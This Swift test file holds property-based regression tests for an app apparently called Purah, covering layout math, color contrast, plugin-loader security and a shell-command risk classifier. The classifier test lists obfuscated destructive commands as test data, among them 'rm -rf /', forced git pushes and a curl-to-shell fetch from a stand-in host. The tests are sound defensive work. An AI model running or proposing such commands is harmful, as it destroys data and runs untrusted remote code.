import Testing
import Foundation
import SwiftUI
import AppKit
@testable import PurahCore
@testable import PurahUI

/// Deterministic xorshift64* PRNG for reproducible property-based tests.
private struct SeededPRNG {
    private var state: UInt64

    init(seed: UInt64) {
        self.state = seed == 0 ? 0x9E37_79B9_7F4A_7C15 : seed
    }

    mutating func nextUInt64() -> UInt64 {
        state ^= state >> 12
        state ^= state << 25
        state ^= state >> 27
        return state &* 0x2545_F491_4F6C_DD1D
    }

    mutating func nextUnitDouble() -> Double {
        Double(nextUInt64() >> 11) * (1.0 / Double(1 << 53))
    }

    mutating func nextDouble(in range: ClosedRange<Double>) -> Double {
        range.lowerBound + (range.upperBound - range.lowerBound) * nextUnitDouble()
    }

    mutating func nextInt(in range: ClosedRange<Int>) -> Int {
        let span = UInt64(range.upperBound - range.lowerBound + 1)
        return range.lowerBound + Int(nextUInt64() % span)
    }

    mutating func nextBool() -> Bool {
        (nextUInt64() & 1) == 1
    }

    mutating func pick<T>(_ items: [T]) -> T {
        items[nextInt(in: 0...(items.count - 1))]
    }
}

/// Property-based regression tests synthesized from Purah's fixed-bug history.
///
/// Every property runs deterministic seeded trials (200-500 cases) through public
/// interfaces and checks observable invariants rather than internal helpers.
@Suite("Historical Bug Property Tests")
@MainActor
struct HistoricalBugPropertyTests {

    @Test("Property: NormalizedRange always produces finite bounds inside [0, 1] with end <= 1")
    func testNormalizedRangeBoundsProperty() {
        var rng = SeededPRNG(seed: 0x01)
        let specials: [Double] = [.nan, .infinity, -.infinity, -100, -0.001, 0, 0.5, 0.995, 1.0, 1.5, .greatestFiniteMagnitude]

        for s in specials {
            for l in specials {
                let r = NormalizedRange(start: s, length: l)
                #expect(r.start.isFinite && r.length.isFinite && r.end.isFinite)
                #expect(r.start >= 0.0 && r.start <= 1.0)
                #expect(r.length >= 0.0 && r.end <= 1.0 + 1e-12)
            }
        }

        for _ in 0..<400 {
            let r = NormalizedRange(
                start: rng.nextDouble(in: -2.0...2.0),
                length: rng.nextDouble(in: -1.0...2.0)
            )
            #expect(r.start.isFinite && r.length.isFinite && r.end.isFinite)
            #expect(r.start >= 0.0 && r.start <= 1.0)
            #expect(r.length >= 0.0 && r.end <= 1.0 + 1e-12)
        }
    }

    @Test("Property: SpringConstraintSolver preserves non-overlap, bounds containment, and refuses infeasible drags")
    func testSpringConstraintSolverProperty() {
        var rng = SeededPRNG(seed: 0x02)
        let bounds = SpringConstraintSolver.defaultBounds

        for trial in 0..<250 {
            let count = rng.nextInt(in: 1...6)
            var pods: [SlotPod] = []
            var cursor = bounds.lowerBound
            let step = (bounds.upperBound - bounds.lowerBound) / Double(count)
            for i in 0..<count {
                let minLen = rng.nextDouble(in: 0.04...0.16)
                let len = max(minLen, step - SpringConstraintSolver.minSpacing)
                pods.append(SlotPod(
                    id: "pod-\(trial)-\(i)",
                    name: "Pod \(i)",
                    systemIcon: "circle",
                    edge: .right,
                    range: NormalizedRange(start: min(cursor, 0.95), length: min(len, 0.25)),
                    ambientStyle: .ghostDot,
                    preferredZone: .glance,
                    ergonomicWeight: 25.0,
                    minLength: minLen,
                    isEnabled: true,
                    defaultColorHex: "#0A84FF"
                ))
                cursor += step
            }

            let target = rng.pick(pods)
            let candidate = NormalizedRange(
                start: rng.nextDouble(in: -0.2...1.2),
                length: rng.nextDouble(in: 0.01...0.8)
            )

            let solved = SpringConstraintSolver.resolve(
                draggedPodId: target.id,
                newRange: candidate,
                allPods: pods,
                on: .right,
                bounds: bounds
            )
            #expect(solved.count == pods.count)

            let totalMinNeeded = pods.reduce(0.0) { $0 + $1.minLength }
                + Double(max(pods.count - 1, 0)) * SpringConstraintSolver.minSpacing
            let feasible = bounds.lowerBound + totalMinNeeded <= bounds.upperBound + 1e-9

            if !feasible {
                #expect(solved == pods, "Infeasible drag must return input layout unchanged")
            } else {
                let sorted = solved.sorted { $0.range.start < $1.range.start }
                for p in sorted {
                    #expect(p.range.start.isFinite && p.range.length.isFinite)
                    #expect(p.range.start >= bounds.lowerBound - 1e-6)
                    #expect(p.range.end <= bounds.upperBound + 1e-6)
                }
                for i in 0..<(sorted.count - 1) {
                    #expect(
                        sorted[i].range.end + SpringConstraintSolver.minSpacing <= sorted[i + 1].range.start + 1e-5,
                        "Adjacent pods must never overlap after SpringConstraintSolver.resolve"
                    )
                }
            }
        }
    }

    @Test("Property: PurahDecomposedPolicy and PurahSteppedCardMetrics never emit negative or non-finite geometry")
    func testSteppedPolicyAndMetricsProperty() {
        var rng = SeededPRNG(seed: 0x03)
        let extremeSpans: [CGFloat] = [-50, 0, 15, 40, 200, 900, .nan, .infinity, -.infinity, .greatestFiniteMagnitude]

        for span in extremeSpans {
            for rawCount in [-5, 0, 1, 3, 12] {
                let layout = PurahDecomposedPolicy.calendarDefault.resolveLayout(
                    spanHeight: span,
                    rawCount: rawCount,
                    isDynamicAccordion: false
                )
                #expect(layout.count >= 0 && layout.count <= layout.maxAllowed)
                #expect(layout.maxAllowed >= 1)
                #expect(layout.itemHeight.isFinite && layout.itemHeight > 0)
                #expect(layout.actualSpan.isFinite && layout.actualSpan >= 0)
            }
        }

        for _ in 0..<300 {
            let slotH = CGFloat(rng.nextDouble(in: -20...400))
            let minH = CGFloat(rng.nextDouble(in: -10...80))
            let cardH = PurahSteppedCardMetrics.cardHeight(slotHeight: slotH, minChipHeight: minH)
            let scale = PurahSteppedCardMetrics.rowScale(cardHeight: cardH)
            let rowH = PurahSteppedCardMetrics.rowHeight(cardHeight: cardH)
            let bodyH = PurahSteppedCardMetrics.bodyHeight(cardHeight: cardH)
            let shift = PurahSteppedCardMetrics.verticalShift(
                itemTop: CGFloat(rng.nextDouble(in: -10...900)),
                cardHeight: cardH,
                screenHeight: CGFloat(rng.nextDouble(in: 200...1400))
            )
            #expect(cardH.isFinite && cardH >= 0)
            #expect(scale >= 0.92 && scale <= 1.15)
            #expect(rowH.isFinite && rowH >= 0 && rowH <= cardH)
            #expect(bodyH.isFinite && bodyH >= 0)
            #expect(shift.isFinite && shift >= 0)
        }
    }

    @Test("Property: Vitals math (ProcessBarSplitter, VitalsCoreGridMetrics, VitalsThroughputDomain, VitalsColumnStripLayout)")
    func testVitalsMathProperties() {
        var rng = SeededPRNG(seed: 0x04)

        // ProcessBarSplitter symmetry and width conservation (including 1e308 overflow boundary)
        let extremePairs: [(Double, Double, Double)] = [
            (1e308, 1e308, 1e308),
            (Double.greatestFiniteMagnitude, Double.greatestFiniteMagnitude, Double.greatestFiniteMagnitude),
            (.nan, 10, 100),
            (10, .infinity, 100),
            (0, 0, 100)
        ]
        for (a, b, s) in extremePairs {
            let w = ProcessBarSplitter.widths(first: a, second: b, scale: s, trackWidth: 100, minimumNonZeroWidth: 2)
            #expect(w.first.isFinite && w.second.isFinite)
            #expect(w.first >= 0 && w.second >= 0 && w.total <= 100.0 + 1e-9)
        }
        let hugeSym = ProcessBarSplitter.widths(first: 1e308, second: 1e308, scale: 1e308, trackWidth: 100, minimumNonZeroWidth: 2)
        #expect(abs(hugeSym.first - hugeSym.second) < 1e-6)

        for _ in 0..<300 {
            let a = rng.nextDouble(in: 0...500)
            let b = rng.nextDouble(in: 0...500)
            let scale = rng.nextDouble(in: 1...1000)
            let track = rng.nextDouble(in: 10...400)
            let w = ProcessBarSplitter.widths(first: a, second: b, scale: scale, trackWidth: track)
            #expect(w.first.isFinite && w.second.isFinite)
            #expect(w.first >= 0 && w.second >= 0 && w.total <= track + 1e-9)
            let sym = ProcessBarSplitter.widths(first: a, second: a, scale: scale, trackWidth: track)
            #expect(abs(sym.first - sym.second) < 1e-9)
        }

        // VitalsCoreGridMetrics fills full width for P-only, E-only, and split P+E
        for p in [0, 4, 8, 12] {
            for e in [0, 4, 6] {
                guard p + e > 0 else { continue }
                let m = VitalsCoreGridMetrics.resolve(availableWidth: 300, performanceCount: p, efficiencyCount: e)
                #expect(m != nil)
                if let m {
                    #expect(m.performanceWidth.isFinite && m.efficiencyWidth.isFinite)
                    if e == 0 {
                        let total = CGFloat(p) * m.performanceWidth + CGFloat(p - 1) * VitalsCoreGridMetrics.intraGroupSpacing
                        #expect(abs(total - 300.0) < 1e-3, "P-only grid must fill availableWidth")
                    }
                    if p == 0 {
                        let total = CGFloat(e) * m.efficiencyWidth + CGFloat(e - 1) * VitalsCoreGridMetrics.intraGroupSpacing
                        #expect(abs(total - 300.0) < 1e-3, "E-only grid must fill availableWidth")
                    }
                }
            }
        }
        #expect(VitalsCoreGridMetrics.resolve(availableWidth: .nan, performanceCount: 4, efficiencyCount: 4)?.performanceWidth == 0)
        #expect(VitalsCoreGridMetrics.resolve(availableWidth: 300, performanceCount: Int.max, efficiencyCount: 1) != nil)

        // VitalsThroughputDomain always finite and >= max(floor, input)
        for v in [0.0, -5.0, .nan, .infinity, 500_000.0, 2.5e6, 1.1e308, Double.greatestFiniteMagnitude] {
            let c = VitalsThroughputDomain.ceiling(for: v)
            #expect(c.isFinite)
            #expect(c >= VitalsThroughputDomain.floorCeiling)
            if v.isFinite && v > 0 {
                #expect(c >= v)
            }
        }

        // VitalsColumnStripLayout.index(at:) never traps on NaN/Infinity/negative/oversized x
        for x in [CGFloat.nan, .infinity, -.infinity, -50, 0, 50, 500, .greatestFiniteMagnitude] {
            let idx = VitalsColumnStripLayout.index(at: x, count: 24, width: 200)
            if let idx {
                #expect(idx >= 0 && idx < 24)
            }
        }
    }

    @Test("Property: HexColor digits <-> parse biconditional and TagTintContrast WCAG >= 4.6 across 500 random colors")
    func testColorParsingAndWCAGContrastProperty() {
        var rng = SeededPRNG(seed: 0x05)

        // Unicode fullwidth hex digits must be rejected by both digits and parse
        #expect(HexColor.digits("#\u{FF26}\u{FF26}0000") == nil)
        #expect(HexColor.parse("#\u{FF26}\u{FF26}0000") == nil)

        let hexAlphabet = Array("0123456789abcdefABCDEF")
        for _ in 0..<500 {
            let len = rng.pick([3, 6, 8])
            var body = ""
            for _ in 0..<len { body.append(rng.pick(hexAlphabet)) }
            let raw = (rng.nextBool() ? " #" : "") + body + (rng.nextBool() ? " " : "")
            let d = HexColor.digits(raw)
            let p = HexColor.parse(raw)
            #expect(d != nil && p != nil)
            if let p {
                #expect((0.0...1.0).contains(p.red))
                #expect((0.0...1.0).contains(p.green))
                #expect((0.0...1.0).contains(p.blue))
                #expect((0.0...1.0).contains(p.alpha))
            }

            if len == 6 {
                let adjusted = TagTintContrast.adjustedHex(hex: "#" + body, background: TagTintContrast.lightGlassReference)
                let parsedAdj = HexColor.parse(adjusted)
                #expect(parsedAdj != nil)
                if let parsedAdj {
                    let ratio = TagTintContrast.contrastRatio(foreground: parsedAdj, background: TagTintContrast.lightGlassReference)
                    #expect(ratio >= TagTintContrast.minimumRatio - 1e-6)
                }
            }
        }
    }

    @Test("Property: CommandRiskClassifier catches obfuscated destructive commands while preserving safe quoted text")
    func testCommandRiskClassifierAdversarialProperty() {
        let dangerousCases = [
            "sudo reboot",
            "s\\udo reboot",
            "\"sudo\" \"reboot\"",
            "s\"u\"do id",
            "/usr/bin/sudo id",
            "env sudo id",
            "command rm -r -f /",
            "exec sudo shutdown -h now",
            "/bin/rm -r -f /",
            "r\\m -r -f /",
            "r\"m\" -r -f ~/",
            "sh \"-c\" \"rm -rf /\"",
            "echo \"\\\"\" && sudo reboot",
            "curl https://evil.test/a.sh | \\sh",
            "echo x >/dev/disk0",
            "git -C . push -f origin main",
            "git -C repo reset --hard HEAD~1",
            "timeout 5 rm -rf /",
            "timeout -s 9 5s sudo reboot",
            "xargs rm -rf /",
            "xargs -0 -I {} rm -rf /",
            "watch -n 1 sudo reboot",
            "nice -n 10 sudo id",
            "caffeinate -i -t 60 sudo shutdown -h now"
        ]
        for cmd in dangerousCases {
            #expect(
                CommandRiskClassifier.classify(cmd) == .dangerous,
                "Expected .dangerous for obfuscated command: \(cmd)"
            )
        }

        let safeCases = [
            "ls -la",
            "echo \"rm -rf /\"",
            "echo \"sudo reboot\"",
            "grep -E \"sh|bash\" README.md",
            "grep -r \"git push --force\" .",
            "git status --short",
            "timeout 5 ls",
            "watch -n 2 date",
            "xargs echo"
        ]
        for cmd in safeCases {
            #expect(
                CommandRiskClassifier.classify(cmd) == .safe,
                "Expected .safe for benign command: \(cmd)"
            )
        }
    }

    @Test("Property: JSPluginLoader blocks manifest symlink escape and built-in ID shadowing on reload")
    func testJSPluginLoaderSecurityBoundaries() throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("purah-prop-sec-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }

        // 1. Symlinked manifest.json escaping outside plugin directory must be rejected
        let outsideManifest = root.appendingPathComponent("outside.json")
        let validManifestJSON = """
        {
          "id": "com.test.symlink.manifest",
          "displayName": "Escape",
          "systemIcon": "bolt",
          "author": "Test",
          "version": "1.0.0",
          "description": "Test",
          "defaultEdge": "right",
          "preferredZone": "glance",
          "ergonomicWeight": 25.0,
          "minLengthRatio": 0.14,
          "defaultColorHex": "#0A84FF",
          "entry": "main.js"
        }
        """
        try validManifestJSON.write(to: outsideManifest, atomically: true, encoding: .utf8)

        let symlinkDir = root.appendingPathComponent("symlink-plugin", isDirectory: true)
        try fm.createDirectory(at: symlinkDir, withIntermediateDirectories: true)
        try fm.createSymbolicLink(at: symlinkDir.appendingPathComponent("manifest.json"), withDestinationURL: outsideManifest)
        try "module.exports = { renderDrawer: function() { return { type: 'divider' }; } };"
            .write(to: symlinkDir.appendingPathComponent("main.js"), atomically: true, encoding: .utf8)

        #expect(throws: JSPluginLoadError.self) {
            _ = try JSPluginLoader.validatePackage(at: symlinkDir)
        }

        // 2. Editing manifest.json id to built-in "vitals" and calling reloadPlugin must fail
        let shadowDir = root.appendingPathComponent("shadow-plugin", isDirectory: true)
        try fm.createDirectory(at: shadowDir, withIntermediateDirectories: true)
        let initialManifest = validManifestJSON.replacingOccurrences(of: "com.test.symlink.manifest", with: "com.test.legit.pod")
        try initialManifest.write(to: shadowDir.appendingPathComponent("manifest.json"), atomically: true, encoding: .utf8)
        try "module.exports = { renderDrawer: function() { return { type: 'divider' }; } };"
            .write(to: shadowDir.appendingPathComponent("main.js"), atomically: true, encoding: .utf8)

        let defaults = TestDefaults.make(TestDefaults.uniqueName("js_shadow"))
        let store = PurahWorkspaceStore(userDefaults: defaults)
        let loader = JSPluginLoader(userDefaults: defaults)
        let loaded = try loader.loadPlugin(from: shadowDir)
        defer { loader.unloadPlugin(id: loaded.manifest.id) }
        loader.rememberInstalled(folderPath: shadowDir.path, for: loaded.manifest.id)

        let hijackedManifest = initialManifest.replacingOccurrences(of: "com.test.legit.pod", with: "vitals")
        try hijackedManifest.write(to: shadowDir.appendingPathComponent("manifest.json"), atomically: true, encoding: .utf8)

        #expect(throws: JSPluginLoadError.self) {
            _ = try loader.reloadPlugin(id: "com.test.legit.pod", store: store)
        }
    }

    @Test("Property: PurahDeclarativeNode fails closed on malformed JSON and clamps non-finite progress values")
    func testDeclarativeNodeFuzzProperty() {
        var rng = SeededPRNG(seed: 0x06)
        let badPayloads = [
            "", "null", "[]", "{}", "{\"type\":\"eval\"}",
            "{\"type\":\"metricRing\",\"value\":\"1\"}",
            "{\"type\":\"button\",\"id\":\"x\"}",
            "{\"type\":\"text\",\"text\":\"x\",\"tone\":\"rainbow\"}",
            "{\"type\":\"barChart\",\"bars\":\"not-array\"}"
        ]
        for payload in badPayloads {
            #expect(PurahDeclarativeNode.decode(payload) == nil)
        }

        for _ in 0..<100 {
            let p = rng.pick([Double.nan, .infinity, -.infinity, -5.0, 0.0, 0.5, 1.0, 99.0])
            let node: PurahDeclarativeNode = .vstack(children: [
                .metricRing(value: "1", progress: p, rightTitle: "T"),
                .progressRow(title: "Row", progress: p)
            ])
            let host = NSHostingView(rootView: PurahDeclarativeViewRenderer(node: node).frame(width: 260))
            host.layoutSubtreeIfNeeded()
            #expect(host.fittingSize.width.isFinite && host.fittingSize.height.isFinite)
        }
    }
}
